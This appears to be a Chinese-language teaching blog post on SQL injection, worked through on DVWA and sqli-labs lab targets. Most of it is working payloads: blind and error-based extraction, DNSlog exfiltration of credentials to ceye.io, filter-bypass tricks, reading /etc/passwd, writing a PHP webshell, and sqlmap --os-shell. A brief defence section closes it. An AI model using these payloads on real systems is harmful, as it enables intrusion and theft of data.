---
id: 1309
title: sql注入
date: 2026-01-12
tags: [漏洞原理, SQL注入, 2026]
status: published
author: K4
cover: null
---

攻击者插入恶意的sql语句，使得程序原本的sql语句产生歧义，从而使攻击者可以达到操纵数据库的目的。

	因此产生的危害有  信息数据被获取  篡改数据 绕过login 甚至能够通过sql所带功能执行系统命令

	前提条件：sql语句要带入到数据库执行。


> ![SQL 注入类型与方式全景图](assets/images/sql-injection.png)
>
> *图：SQL 注入类型与方式全景图*

## （一）sql注入分类

SQL注入根据不同的分类方法会有多种类别。但依照最大的区别特征而言，主要分为显注和盲注两类，但是按照请求方式，以及出现的位置，又有dnslog注入，报错注入等等。。。


### 1、显注

显注是指，当攻击者拼接SQL语句注入时，网站会把SQL语句的执行结果显示在网页上。

#### 探测阶段

制作sql数据库的报错，利用order by判断该表有几列

```mysql
SELECT first_name, last_name FROM users WHERE user_id = '$id';"
SELECT first_name, last_name FROM users WHERE user_id = 'id order by 4';  #语句未闭合
SELECT first_name, last_name FROM users WHERE user_id = 'id' order by 4#'; #利用order by语句判断该表有几列
```


接下来利用联合查询，查看一下我们要查询的数据会被回显到哪里。

这里尝试注入 `1' and 1=2 union select 1,2 #

从而得出First name处显示结果为查询结果第一列的值，surname处显示结果为查询结果第二列的值，


查询数据库名和当前用户

```mysql
xxx WHERE user_id = 'id' union select user(),database() #';		#利用联合查询，查询当前用户和数据库名字 ！！注意必须要查询两个字段不然会报  The used SELECT statements have a different number of columns 错误

```


利用数据库特征，查询所有的数据库名

为了获取到整个数据库的特征。我们要首先介绍一下，mysql和MariaDB数据库的一个特征，即information_schema库。

information_schema 库用于存储数据库**元数据**(关于数据的数据)，例如数据库名、表名、列的数据类型、访问权限等。


```
`information_schema` 库中的`SCHEMATA`表存储了数据库中的所有库信息，`TABLES`表存储数据库中的表信息，包括表属于哪个数据库，表的类型、存储引擎、创建时间等信息。`COLUMNS` 表存储表中的列信息，包括表有多少列、每个列的类型等

information_schema  库用于存储数据库元数据(关于数据的数据)，例如数据库名、表名、列的数据类型、访问权限等存储量
					mysql和mariadb中的默认数据库 相当于书中的目录
	
	SCHEMATA  存储了数据库中的所有库信息
	TABLES    存储了所有数据库中的所有表信息
	COLUMNS   存储了所有表中的列信息，包括表有多少列、每个列的类型等
```


构造以下语句可以查到所有的库名。

#### 查库名

```mysql
select * from  SCHEMATA\G;   #从SCHEMATA表里面查询所有库信息。
select SCHEMA_NAME from  SCHEMATA; #SCHEMA_NAME代表库名 
```


```mysql
xxx WHERE user_id = 'id' union select 1,schema_name from information_schema.schemata #';	
```


#### 查特定库里面的表名

```mysql
select * from tables\G; #从tables这个表里面可以查询所有库里面的表信息
select TABLE_NAME from tables where TABLE_SCHEMA="dvwa"; #筛选当 库名等于dvwa时 TABLE_SCHEMA="dvwa"时 数据库有那些表名
```


利用查询到的库名查询表名

```mysql
xxx WHERE user_id = 'id' union select 1,table_name from information_schema.tables where table_schema= 'dvwa'# ';
```


利用查询到的表面查询表里面的字段


#### 查特定库里面的表里面的列名

```mysql
 select * from COLUMNS\G; #查询COLUMNS表里面整个数据库里面的 列信息
 
 select COLUMN_NAME from COLUMNS where TABLE_SCHEMA="dvwa" and TABLE_NAME="guestbook"; # 删选当数据库=dvwa 和dvwa库里的表名为guestbook时，guestbook里面包含那些列。
 
```


```mysql
xxx WHERE user_id = 'id' union select 1,column_name from information_schema.columns where table_schema= 'dvwa'and table_name= 'users'#';
```


利用查询到的库名，表名，和列名，来查询想要的数据。

```mysql
id' union select user,password from dvwa.users#
```


### 2、盲注

盲注与显注相反，网站不会把SQL语句的执行结果显示出来。盲注还分为时间性盲注和布尔型盲注两者。

#### 2.1布尔盲注

通过以下语句判断是否有sql注入  是与否

```
1

1 and 1=1

1 and 1=2 
```

```mysql
1' and length(user())>4#  #可以通过此语句判断字符长度
1' and substring(user(),1,1)='a'#  # 可以通过此语句挨个判断每个字符是多少
```

通过burp来辅助判断每位字符都是什么


##### 盲注库名

我们可以依照显著的顺序，构造盲注的攻击语句。从而拿下整个数据库。

比如，显著查找数据库库名：

```mysql
1' and 1=2 union select 1,schema_name from information_schema.schemata #
```

盲注更加复杂一些，要分解为以下几个步骤：

1.注入查询有几个库

```mysql
1' and (select count(schema_name) from information_schema.schemata) <6 #
##	查询数据库数量是否小于6
```

2.注入第一个库名长度

```mysql
SELECT first_name, last_name FROM dvwa.users WHERE user_id = '1'and (select length(schema_name) from information_schema.schemata limit 0,1);

1'and ((select length(schema_name) from information_schema.schemata limit 0,1)=18)#
##先查出字段在判断是否等于8
1' and length((select schema_name from information_schema.schemata limit 0,1))=18 #
## limit 0,1代表截取第一行。limit 0,2代表截取前两行，limit 1,1，代表截取第二行。limit 2,3代表截取从第三行到第五行。
```

3.注入第一个库名

```
1' and substring((select schema_name from information_schema.schemata limit 0,1),1,1)='i' #
1' and substring((select schema_name from information_schema.schemata limit 0,1),2,1)='n' #

这两条也可以用ASCII码代替。
1' and ascii(substr((select schema_name from information_schema.schemata limit 0,1),1,1))=105 #
1' and ascii(substr((select schema_name from information_schema.schemata limit 0,1),2,1))=110 #

事实上这个库名我们知道是默认的information_schema
```

##### 盲注表名

与上面的逻辑一样。盲注表名也分为三个步骤：1.盲注查询库内有多少个表；2.盲注查询库内第一个表表名的长度；3.盲注查询库内第一个表的表名

1.盲注查询库内有多少个表

```
1' and (select count(table_name) from information_schema.tables where table_schema='dvwa')=2 #
```

2.盲注查询库内第一个表表名的长度

```
1' and length((select table_name from information_schema.tables where table_schema='dvwa' limit 0,1))<15 #
1' and length((select table_name from information_schema.tables where table_schema='dvwa' limit 0,1))=9 #
```

3.盲注查询库内第一个表的表名

```
1' and (substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))='g' # 
1' and (substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),2,1))='u' #
1' and (substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),3,1))='e' #
依照此逻辑可以依次推出余下字符
```

接下来也可以推第二张表

```
1' and length((select table_name from information_schema.tables where table_schema='dvwa' limit 1,1))=5 #
```

```
1' and (substr((select table_name from information_schema.tables where table_schema=database() limit 1,1),1,1))='u' #
1' and (substr((select table_name from information_schema.tables where table_schema=database() limit 1,1),2,1))='s' #
1' and (substr((select table_name from information_schema.tables where table_schema=database() limit 1,1),3,1))='e' #
1' and (substr((select table_name from information_schema.tables where table_schema=database() limit 1,1),4,1))='r' #
1' and (substr((select table_name from information_schema.tables where table_schema=database() limit 1,1),5,1))='s' #
```

##### 盲注列名

逻辑与上文是一样的，三步骤。

1.判断users表中有多少列。


```
1' and (select count(column_name) from information_schema.columns where table_schema=database() and table_name='users')=8 #
```

2.判断每一列的列名长：

```
1' and length((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 0,1))=7#
1' and length((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 3,1))=4#
1' and length((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 4,1))=8#
```

3.判断第四列列名。

```
1' and (substr((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 3,1),1,1))='u'#
1' and (substr((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 3,1),2,1))='s'#
1' and (substr((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 3,1),3,1))='e'#
1' and (substr((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 3,1),4,1))='r'#
```

4.判断第五列列名。

```
1' and (substr((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 4,1),1,1))='p'#
1' and (substr((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 4,1),2,1))='a'#
1' and (substr((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 4,1),3,1))='s'#
1' and (substr((select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 4,1),4,1))='s'#

（后略）
```

##### 盲注数据

数据库名，表名，列名，现在都推出来了，现在则是查看列里的内容。

```
1' and (select count(*) from dvwa.users)=5# （判断列中有几条记录）
1' and length(substr((select user from users limit 0,1),1))=5# （判断user这一列的第一条记录的长度是否为5)
1' and substr((select user from users limit 0,1),1,1)='a' # (判断user这一列的第一条记录的第一个字段是否为a)
1' and substr((select user from users limit 0,1),2,1)='d'# (判断user这一列的第一条记录的第二个字段是否为d)
1' and substr((select user from users limit 1,1),1,1)>'g'# (判断user这一列的第二条记录的第一个字段ascii码值是否为大于g)
```

#### 2.2时间盲注

这种情况下就可以考虑盲注的另外一种形式，时间注入

时间盲注与布尔型注入的区别在于，时间注入是利用sleep()或benchmark()等函数让数据库执行的时间变长。

时间盲注多与if函数结合使用。如：`if(a,b,c)`，此if语句的含义是，如果a为真则返回值为b,否则返回值为c。

如：`if(length(database())>1,sleep(5),1)`它的含义为，如果当前数据库名字符长度大于1，则执行sleep函数使数据库执行延迟，否则则返回1。

所以时间注入的本质也是布尔注入，只不过是用数据库是否延迟执行的方式来表达是与否的逻辑。

下面我们注入`1%27%20and%20if(length(database())>1,sleep(5),1)--+`

%27为引号的url编码。

来看。

```mysql
##判断information_schema.schemata表中schema_name列中第一行数据的字符长度是否大于1
?id=1' and if(length((select schema_name from information_schema.schemata limit 0,1))>1,sleep(3),1)--+

##判断information_schema.schemata表中schema_name列中第一行数据中的第一个字符是否等于i
?id=1' and if(substr((select schema_name from information_schema.schemata limit 0,1),1,1)='i',sleep(3),1)--+

1' and if(substring((select schema_name from information_schema.schemata limit 0,1),1,1)='i',sleep(3),1)--+


```


在显注与盲注的基础上划分，按照参数位置，请求方式等等又可以划分以下类型的sql注入。

### 3、不同请求方式的注入

#### 3.1 get请求方式的SQl注入

例子出自sqli-labs，less-1


按照提示输入合法参数 ?id=1


尝试在输入中加入’ 检查是否存在注入点。发现输入后，页面有提示错误，表示有注入点，并且是显注。


利用order by猜测所在表有几列，方便后面用于展示


Less-1/?id=id' union select 1,2,3--+，利用前面语句无法正常展示，联合查询让后面语句成功在页面展示。


使用sqlmap进行注入测试
使用命令：`sqlmap -u "http://192.168.0.180/sqli-labs/Less-1/?id=1" -p id`


#### 3.2 post请求方式的注入

打开靶机sqli-labs，进入less-11页面


先使用dumb用户进行登录。


尝试抓包查看数据包
发现这里用的是post请求，同时URL中也不再显示参数。


尝试通过修改数据包的post参数，加入’测试能否注入
发现web报错，说明有注入点。


使用sqlmap进行注入测试
使用sqlmap -r测试。


### 4. 特殊位置的注入

#### 4.1 存在于cookie中的注入

打开靶sqli-labs,Less-20页面。


输入正常参数进行测试
发现有两个页面


使用burpsuite进行扫描
第二个数据包cookie存在注入点。


使用sqlmap进行注入测试
`sqlmap -u "http://192.168.0.180/sqli-labs/Less-20/index.php" --risk=3 --level=5 --cookie="uname=Dumb" `

#### 4.2 存在于User-Agent 中的注入

打开靶机sqli-labs,Less-18页面


请求正文中的uname和passwd的值一定要是数据库中存在的用户名和对应的密码，因为这关代码会先判断数据库中是否有该用户名和密码的用户，如果有才会将User-Agent和客户端ip信息写入数据库

burp抓包在User-Agent中加入引号进行测试

发现浏览器存在报错，存在注入点


在brupsuite的repeater选项卡中。

注入`' or updatexml(0,concat(0x2b5e,version()),0),",")#`

关于这个语句的含义，将在后文中详述。这里只是举例，sql注入存在的特殊位置。


可以发现注入出了数据库版本。

注入`' or updatexml(0,concat(0x2b5e,database()),0),",")#`


可以发现注入出数据库名。

###  5.利用DNSLOG注入

在前面的章节中，我们已经学习了DNS的原理和DNS服务的搭建。当DNS服务被请求时，会在DNSlog中留下相应的日志。

这种特性可以帮助我们在许多没有回显的漏洞利用中得到便利。

善于使用这个机制，可以在windows搭载数据库的环境中将盲注变为显注。

```bash
SELECT first_name, last_name FROM users WHERE user_id = '1'  and LOAD_FILE(CONCAT('\\\\',(select database(),'ubs9hj.ceye.io')))#'


id' union SELECT LOAD_FILE(CONCAT('\\\\',database(),'nypwwz.ceye.io'))#

1'select load_file(concat('\\\\',database(),'.ubs9hj.ceye.io\\AB'))#


SELECT first_name, last_name FROM users WHERE user_id = '1' and 1=2 union select 2,load_file(concat('\\\\',database(),'.nypwwz.ceye.io\\AB'))#

select load_file(concat('\\\\',database(),'.ubs9hj.ceye.io\\AB'));


SELECT first_name, last_name FROM users WHERE user_id = '1' and 1=2 union select 2,load_file(concat('\\\\',database(),'.ubs9hj.ceye.io\\AB'))#'

1' and 1=2 union select 2,load_file(concat('\\\\',database(),'.ubs9hj.ceye.io\\AB'))#


1' and 1=2 union select 2,load_file(concat('\\\\',(select table_name from information_schema.tables where table_schema=database() limit 0,1),'.ubs9hj.ceye.io\\AB'))#
1' and 1=2 union select 2,load_file(concat('\\\\',(select table_name from information_schema.tables where table_schema=database() limit 1,1),'.ubs9hj.ceye.io\\AB'))#
1' and 1=2 union select 2,load_file(concat('\\\\',(select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 0,1),'.ubs9hj.ceye.io\\AB'))#
1' and 1=2 union select 2,load_file(concat('\\\\',(select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users' limit 1,1),'.ubs9hj.ceye.io\\AB'))#

1' and 1=2 union select 2,load_file(concat('\\\\',(select user from dvwa.users limit 0,1),'.ubs9hj.ceye.io\\AB'))#
1' and 1=2 union select 2,load_file(concat('\\\\',(select password from dvwa.users limit 0,1),'.ubs9hj.ceye.io\\AB'))#


1'and 1=2 union select user,password from dvwa.users#


select column_name from information_schema.columns where table_schema= 'dvwa' and table_name= 'users'

(select table_name from information_schema.tables where table_schema=database() limit 0,1)
```

### 6.基于报错的注入

基于报错的注入有很多种形式。

这里主要介绍利用XPath语法错误进行注入和主键重复报错注入。

#### 6.1 利用XPath语法错误进行注入

这里选用sqli-lab靶场的第六关。


可以看到这个报错回显在页面上，可能有sql注入。

利用xpath语法错误来进行报错注入主要利用`extractvalue`和`updatexml`两个函数。
使用条件：**mysql版本>5.1.5**

extractvalue函数

```mysql
正常语法：extractvalue(xml_document,Xpath_string);
第一个参数：xml_document是string格式，为xml文档对象的名称
第二个参数：Xpath_string是xpath格式的字符串
作用：从目标xml中返回包含所查询值的字符串
```

第二个参数是要求符合xpath语法的字符串，如果不满足要求，则会报错，并且将查询结果放在报错信息里，因此可以利用。

常见用法：

```mysql
id=1" and(select extractvalue("anything",concat('~',(注入语句))))--+
id=1" and(select extractvalue(1,concat('~',(select database()))))--+
id=1" and(select extractvalue(1,concat(0x7e,@@version)))--+
```

```
注：
0x7e  是~的asccii码
concat(‘a’,‘b’)=“ab”
version()=@@version
‘~‘可以换成’#’、’$'等不满足xpath格式的字符
extractvalue()能查询字符串的最大长度为32，如果我们想要的结果超过32，就要用substring()函数截取或limit分页，一次查看最多32位
```


updatexml函数与extractvalue函数极为相似。

```
id=1" and updatexml (1,concat(0x7e,database()),1)--+

## database() 替换想要查询的语句
```

当concat函数内拼接出的字符不符合xpath格式时，会报错，并将报错结果带回来。


```
" and (select updatexml(1,concat(0x7e,(select database()),1)--+
##查询当前数据库名称


?id=1" union select updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema = 'security' limit 0,1),0x7e),1) --+
##查询表名

" and (select updatexml(1,concat(0x7e,(select group_concat(column_name)from information_schema.columns where table_name="users")),0x7e))
##查询当前表有那些列

?id=1" union select updatexml(1,concat(0x7e,(select group_concat(username) from users),0x7e),1) --+
##查询用户

?id=1" union select updatexml(1,concat(0x7e,(select group_concat(password) from users),0x7e),1) --+
##查询密码

?id=1" and (select updatexml(1,concat(0x7e,(select group_concat(table_name)from information_schema.tables where table_schema=database())),0x7e))
##查询当前库有那些表

?id=1" and (select updatexml(1,concat(0x7e,(select group_concat(COLUMN_NAME)from columns)),0x7e))
##这语句执行成功后会报出“Table 'security.columns' doesn't exist” 这行字，大概意思就是security库里面没有columns这张表，从而推断出当前数据库名是security
```

爆出表截图


爆出users表里面有那些列


爆出用户截图


爆出密码截图


#### 6.2 利用主键重复报错进行注入

利用concat+rand()+group_by()导致主键重复。数据库会报错然后将查询结果返回。

这种报错方法的本质是因为floor(rand(0)*2)的重复性，导致group by语句出错。group by key的原理是循环读取数据的每一行，将结果保存于临时表中。读取每一行的key时，如果key存在于临时表中，则不在临时表中更新临时表的数据；如果key不在临时表中，则在临时表中插入key所在行的数据。

一个常见的语句如下：

`and (select 1 from (select count(*),concat(user(),floor(rand(0)*2))x from information_schema.tables group by x)a);`

让我们逐步拆解这个语句。

rand()：生成0~1之间的随机数。


floor函数，其功能是向下取整。

那么floor(rand(0)*2))，rand()：生成0到1之间的随机数。乘以二就是0到2之间的随机数，向下取整，结果只能是0和1.


groud by 对数据进行分组，可以看到原本结果只有0和1，于是只分成了两组。


count(*)简单说就是个计数的函数；这里和group by合用用来计算每个分组出现的次数。


那么最终的payload是：

```
' union select 1 from (select count(*),concat((slelect语句),floor(rand(0)*2))x from "一个很大的表" group by x)a--+
```

这里表示，按照x分组，x分组为`floor(rand(0)*2`产生的随机值即0和1。因为rand()函数会因为表有很多行而执行多次，产生多个0和1。

所以，当在group by对其进行分组的时候，会不断的产生新分组，当其反复执行，发先分组1已结存在时，就有会报错。

```
' union select 1 from (select count(*),concat((select user()),floor(rand(0)*2))x from information_schema.tables group by x)a--+

' union select 1 from (select count(*),concat((select user())," ",floor(rand(0)*2))x from information_schema.tables group by x)a

' union select 1 from (select count(*),concat((select database())," ",floor(rand(0)*2))x from information_schema.tables group by x)a

' union select 1 from (select count(*),concat((select table_name from information_schema.tables where table_schema=database() limit 0,1) ," ",floor(rand(0)*2))x from information_schema.tables group by x)a

' union select 1 from (select count(*),concat((select column_name from information_schema.columns where table_name="TABLE_NAME" limit 0,1) ," ",floor(rand(0)*2))x from information_schema.tables group by x)a

' union select 1 from (select count(*),concat((select COLUMN_NAME from TABLE_NAME limit 0,1) ," ",floor(rand(0)*2))x from information_schema.tables group by x)a


```


### 7.二阶注入

二次注入，可以概括为以下两步:
• 第一步：插入恶意数据
进行数据库插入数据时，对其中的特殊字符进行了转义处理，在写入数据库的时候又保留了原来的数据。

• 第二步：引用恶意数据
开发者默认存入数据库的数据都是安全的，在进行查询时，直接从数据库中取出恶意数据，没有进行进一步的检验的处理。

这个例子出自sqli-lab的24关。

首先注册一个`admin'#`的用户,密码为123456。


然后更改`admin'#`的用户的密码。

 

而实际上，此次更改的是用户`admin`的密码。


### 8.宽字节注入

宽字节注入是数据库编码采用GBK编码时所产生的漏洞。尽管现在使用GBK编码的数据库已不多见，但由于这个漏洞绕过网站转义机制的经典性，仍然具有很大的启发意义。

下图为MariaDB默认的编码，通过 `alter database [数据库名] character set [字符集名]`，可以修改数据库编码。如果改为GBK编码，这一漏洞就会存在。


下面的例子出自sqli-lab的第32关。


当我们输入`'`时，会发现网站防御机制利用`\` 对`'` 进行了转义，使其被看做一个字符而非数据库查询语句。   


mysql在使用GBK编码的时候，会认为两个字符为一个汉字，例如%ab%5c就是一个汉字（前一个ascii码大于128才能到汉字的范围,如%ab，%df）。网站在过滤 ' 的时候，往往是利用反斜杠转义将 `'` 转换为 `\'` 。所以如果我们输入%ab%27（%27就是单引符号会被转义成`\' `也就是`%5c%27`），在后台`%ab`会将`%5c`“吃掉”，组成一个汉字（%ab%5c是一个汉字）。

如下图，出现数据库报错，说明单引号起作用了。


接下来就可以利用手工注入进行余下的部分了。


### 9. 堆叠注入攻击

数据库的堆叠查询可以执行多条语句，多语句之间可以用分号隔开。

堆叠注入就是利用这个特点，可以在第二个SQL语句中构造自己要执行的语句。

但是因为这是在上一条语句执行完毕之后才会执行第二条语句，所以在页面无法直接显示第二条语句的执行结果。

以下例子出自sqli-lab第38关。

注入如下语句：

```mysql
?id=1';update users set password='123456' where username='Dumb';--+
##更改dumb的密码
?id=2'; insert into users(id,username,password) value(17,"zhangsan","321")--+
##新增一个用户
```


不过在执行完更新语句或者新增语句过后，在进行正常访问，看注入是否执行成功。


## （二）sql注入绕过

绝大部分的网站防御机制，无论是过滤、转义或是商业waf，都是基于某种正则表达式的规则匹配而运作的。也就是说，攻击者的行为一旦匹配了某种正则表达式所预料到的特征，就可能被拦截。而绕过防御机制则是，将简单的攻击语句复杂化，使其出乎编写防御程序者的意料，同时确保被复杂化的攻击语句保持原有的功效。下面将介绍几种常见的绕过思路：

### 2.1 大小写绕过

一般来说，只要网站考虑了防御机制，现在的设计者是不会忘记注意大小写的。但我们还是把绕过思路从简单到复杂的讲述出来，大小写绕过是最简单的一种绕过方法，它成功的前提是网站防御规则中只匹配了字母小写的攻击语句特征。如`select`可能会被规则发现，`SeLeCt`则不会。

```
fsec.com/index.php?page_id=1' and 1=2 uNIoN sELecT 1,2,3,4#
```

### 2.2 双写绕过

在某些网站，会对用户提交的一段字符进行匹配，对其认为危险的字符删除，同时放过余下其认为安全的字符。

例如，用户输入`1' and 1=2 union select 1,2,3,4#`，经过网站的过滤机制，服务器实际接收到的则是`1' and 1=2 1,2,3,4#`

此时可以双写绕过：

```
fsec.com/index.php?page_id=1' UNIunionON SELselectECT 1,2,3,4#
```

经过网站过滤机制，` UNIunionON SELselectECT`实际变成了` UNION SELECT`。但要注意，这只适用于网站防御机制只匹配一次、过滤一次的情况。如果网站正则具有循环匹配，循环过滤直至匹配不到的机制，那么这种绕过方法就不再适用了。

### 2.3 编码绕过

如果网站防御机制未考虑过各类编码情况，那么将攻击语句编码后再发送也是一种很好的方法。

#### 2.3.1 URL编码

通常来说，在浏览器输入URL时，浏览器会对一些字符进行URL 编码如，空格变为%20、单引号%27、左括号%28、右括号%29。而服务器收到后会对其进行解码。如果网站具备防御机制，则会对解码后的内容进行规则匹配。然而一些程序在执行了过滤之后还会执行一次不必要的解码，

比如我们输入带有url编码的字符串：

`1%2527%20and%201%253d1%23`,这条字符在会被解码为：`1%27 and 1%3d1#`，其中没有`'`和`=`，假设这样就不会触发某些防御规则，然而当waf放过这串字符后，网站程序又会执行一次不必要的解码，再次解码后文本变成如此：`1' and 1=1#`，这一条将被数据库执行。

#### 2.3.2 十六进制编码

主要用于where语句后的**引号**问题，如：

```
1' and 1=2 union select 1,table_name from information_schema.tables where table_schema= 'dvwa'#
1' and 1=2 union select 1,table_name from information_schema.tables where table_schema= 0x64767761#
```


```
1 and 1=2 union select 1,load_file('/etc/passwd');#
1 and 1=2 union select 1,load_file(0x2F6574632F706173737764);#
```


#### ==2.3.3 char()函数==


### 2.4 注释绕过

#### 2.4.1 注释绕过针对空格的过滤

```
1' and 1=2 union/**/select 1,2 #
```


#### 2.4.2 内联注入

``/*![数据库版本][数据库函数]*/``，和注释``/**/``的区别是多了一个感叹号，可选的数据库版本号。

这种注释在mysql中叫做内联注释，当实际的版本等于或是高于写入的[数据库版本]，应用程序就会将注释内容解释为SQL命令，否则就会当做注释来处理。默认情况下，不添加数据库版本也会当做SQL命令来执行。

内联注释可以用来包裹数据库关键字和非关键字。

```
1' and 1=2 /*!UNION*/ /*!SELECT*/ 1,2#
1'/*asdw*/and/**/1=2/**//*!50000UNION*//*abcd*//*!50000SELECT*//**/1,2#
```


### 2.5 等价语句替换

在有些函数或命令因其关键字被检测出来而无法使用的情况下，我们可以考虑使用与之等价或类似的代码替代其使用。

```
sleep() 与 benchmark()
concat_ws() 与 group_concat()
mid()=substr()=substring()
```

sleep()与benchmark()

mysql中可用BENCHMARK(50000000,MD5(‘A’))产生延迟，执行MD5()50000000次，产生的延迟时间和服务器性能有关。


concat_ws() 与 group_concat()

````
concat(str1,str2,…) //没有分隔符得连接字符串,
concat_ws(separator,str1,str2,…) //含有分隔符得连接字符串
group_concat(str1,str2,…) //连接一个组的所有字符串，并以逗号分割每条数据
````


### 2.6 常见过滤字符及绕过

当空格被过滤后，可通过以下方法绕过：

```
注释代替空格
select * from tb1 where name='asd';
等价：
select/**/*/**/from/**/tb1/**/where/**/name='asd';

括号代替空格
mysql中可用()来代替空格。可以用括号包裹非数据库关键字
select name from tb1 where name ='asd';
等价：
select(name)from(tb1)where(name)=('asd');

引号代替空格
mysql中可用单引号或双引号来代替空格。
select name from tb1 where name ='asd' and 1=1;
等价：
select name from tb1 where name ='asd'and'1'='1';

特殊字符代替空格
如下特殊字符可代替空格：
%09	水平定位符号%0a	换行符%0c	换页符%0d	回车%0b	垂直定位符号

用Tab代替空格 
```

过滤union\\select

```
绕过示例：过滤代码 union select user,password from users
绕过方式 1 && (select user from users where userid=1)='admin'
十六进制字符绕过select ——> selec\x74union——>unio\x6e
大小写绕过SelEct
双写绕过selselectectuniunionon
urlencode，ascii(char)，hex，unicode编码绕过关键字
内联绕所有/*!union*//*!select*/ 
```

过滤引号

```
可通过注释、括号、内联注释代替引号。
字符串可写作0x十六进制。
select * from tb1 where name='asd';
等价
select * from tb1 where name=0x617364; 
```

过滤=

```
?id=1' or 1 like 1#可以绕过对 = > 等过滤
or '1' IN ('1234')#可以替代= 
```

过滤逗号

```
在使用mid，substr，substring函数的时候，如果逗号被过滤，可以通过from x for y代替。
select mid(user(),1,2);				#从第一个字符开始截取2个
等价
select mid(user() from 1 for 2);	#从第一个字符开始截取2个 
```

过滤注释符

```
测试中通常需要通过注释符屏蔽后面的语句，否则容易报错，但注释符被过滤了。
例如：select * from tb1 where id=$_GET[‘id’] limit 1; //limit1是我们想要屏蔽的语句。
1.通过;结束语句，如果系统不支持堆查询注入，那么后面语句不会执行，或者执行了也能屏蔽错误。
select * from tb1 where id=1; limit 1;
2.整数型注入不受影响
select * from tb1 where id=1 or 1=1 limit 1;
3.字符型注入,传入的参数前后被加上了引号，select * from tb1 where id='$_GET['id']' limit 1; 
这时候可以传入1' or '1'='1  ，再拼接上引号后就能完整。
select * from tb1 where id='1' or '1'='1' limit 1; 
```

过滤where

```
逻辑绕过过滤代码 1 && (select user from users where user_id = 1) = 'admin'
绕过方式 1 && (select user from users limit 1) = 'admin' 
```

过滤limit

```
逻辑绕过过滤代码 1 && (select user from users limit 1) = 'admin'
绕过方式 1 && (select user from users group by user_id having user_id = 1) = 'admin'#user_id聚合中user_id为1的user为admin 
```

过滤group by

```
逻辑绕过过滤代码 1 && (select user from users group by user_id having user_id = 1) = 'admin'
绕过方式 1 && (select substr(group_concat(user_id),1,1) user from users ) = 1 
```

过滤select

```
逻辑绕过过滤代码 1 && (select substr(group_concat(user_id),1,1) user from users ) = 1
绕过方式 1 && substr(user,1,1) = 'a' 
```

过滤hex

```
逻辑绕过过滤代码 1 && substr(user,1,1) = unhex(61)
绕过方式 1 && substr(user,1,1) = lower(conv(11,10,16)) #十进制的11转化为十六进制，并小写。 
```

过滤substr

```
逻辑绕过过滤代码 1 && substr(user,1,1) = lower(conv(11,10,16)) 
绕过方式 1 && lpad(user(),1,1) in 'r' 
```

过滤and，or

```
#等价关键字，在很多时候，当关键字被过滤后，可通过与其等价的其他关键字来绕过。
等价and
假如：select * from tb1 where id=1 and 1=1
此时和and等价关键字有：like（1 like 1。like可跟通配符。），rlike（1 rlike 1 rlike可跟正则表达式。），regexp（1 regexp 1 regexp可跟正则表达式。），&（1 && 1 ，逻辑与），&&（1 & 1，按位与，任意数&0的值为0），与and的结果都是1.

等价or
假如：select * from tb1 where id=1 or 1=1;
此时等价or的关键字有：||	（逻辑或），|	（按位或），任意数|0的值为任意数
```

## 


## （三）sql注入提权

### 1、利用SQL注入读取与写入文件

#### （1） 利用SQL注入读取文件

利用load_file()函数可以读取数据库有权限读取的文件。

如，读/etc/passwd

`1' and 1=2 union select 1,load_file('/etc/passwd');#`


#### （2）利用SQL注入写入文件

利用outfile函数可以在数据库有写权限的目录写入文件。

##### 2.1 将数据库查询结果写入文件

如将对user和password的查询结果写入/var/www/html目录下命名为1.bak的文件中：

```
1' and 1=2 union select user,password from users into outfile '/var/www/dvwa/plus/1.bak'#
```


出现这种报错是因为数据库在/var/www/html目录下没有写入权限。

我们作弊，给这个目录777权限。然后重新执行此语句。


查看服务器发现文件成功写入  或者通过web下载文件。


其中密码为MD5加密的值，可以在MD5在线解密网站解密https://www.bejson.com/enc/md5dsc/


##### 2.2 写入一句话木马

利用outfile函数可以将一句话木马写入到一个文件内，并保存在数据库有写入权限的web路径下。

```
1' and 1=2 union select 1,'<?php @eval($_POST[123])?>' into outfile '/var/www/dvwa/cool.php'#
```


我们作弊查看服务器该路径，发现已经写入了文件。


浏览器访问这个文件，发现其存在，空白说明php代码已被解析。


我们可以用Cknife工具连接这个webshell


#### （3） 利用sqlmap获得shell权限

Sqlmap证明存在注入并确保有dba权限。所谓DBA权限就是数据库的最大权限。在MariaDB数据库中一般为root。在sql注入中，只要注入权限为DBA用户所管理的库时，才能行使数据库的完整权限，执行文件写入等操作。前文手注写入木马也是基于这个前提。

```shell
sqlmap -u "http://192.168.10.112/vulnerabilities/sqli/?id=1&Submit=Submit#" --cookie="PHPSESSID=vmhebkhe3pl91nmpij1kfnr7f7; security=low" --is-dba
```


`current user is DBA: True`代表其具备DBA权限。

在sqlmap中`--os-shell`代表sqlmap将尝试获取shell。

```
sqlmap -u "http://192.168.10.112/vulnerabilities/sqli/?id=1&Submit=Submit#" --cookie="PHPSESSID=vmhebkhe3pl91nmpij1kfnr7f7; security=low" --os-shell
```

选择对相应的中间件类型，这里用的lamp,所以选PHP


选择2制定web站点路径


输入上传目录/var/www/html


获得os shell


## （四）sql注入防御措施

### 1、过滤

可以对用户提交的敏感字符进行过滤和拦截。

### 2、转义

可以对用户提交的敏感字符进行转义。

### 3、参数化查询

参数化查询也叫做预处理，它分两个步骤处理用户的输入。

+ 网站应用程序指定了查询语句结构，并为用户输入的每个数据预留了占位符。
+ 网站应用程序指定每个占位符的内容。

在第二个步骤中，用户输入被填入占位符，但不会改变第一个步骤中预设好的查询语句结构。这样，网站应用程序就不会将用户输入判断为sql语句执行了，而会把用户的输入当做一个整体去查询。

